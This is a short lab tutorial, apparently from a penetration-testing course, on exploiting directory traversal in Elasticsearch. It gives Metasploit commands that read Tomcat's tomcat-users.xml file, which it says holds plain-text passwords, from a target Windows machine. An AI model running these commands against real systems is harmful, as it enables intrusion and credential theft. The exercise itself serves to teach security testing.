# Elastic search steal files with directory traversal

## Pre requisites
[Intro to Nmap and Metasploit](intro-nmap-metasploit)

## Intro
A directory traversal attack allows an attacker to access files outside of a web
servers root directory. In the following attack we exploit a vulnerability in
the elasticsearch service.
Normally we would access json files from:

But if we prepend the path with /../ we can trick the server into moving up a
directory. In fact we can move up to the very top level of the filesystem by
repeating this several times ../../../../../../../ if we go too far we will
still be at the top level of the filesystem, this gives us a reliable starting
point from which we can specify any file on the filesystem, for example the
tomcat-users.xml file which typically contains plain text passwords ;)

## Activity
(Needs to be url encoded because this is a http directory traversal hack)

    use auxillary/scanner/http/elasticsearch_traversal
    set RHOST [IP of windows machine]
    set FILEPATH Program%20Files/Apache%20Software%20foundation/tomcat/apache-tomcat-8.0.33/conf/tomcat-users.xml

## Extensions

[Tomcat remote code execution](tomcat-remote-code-ex)
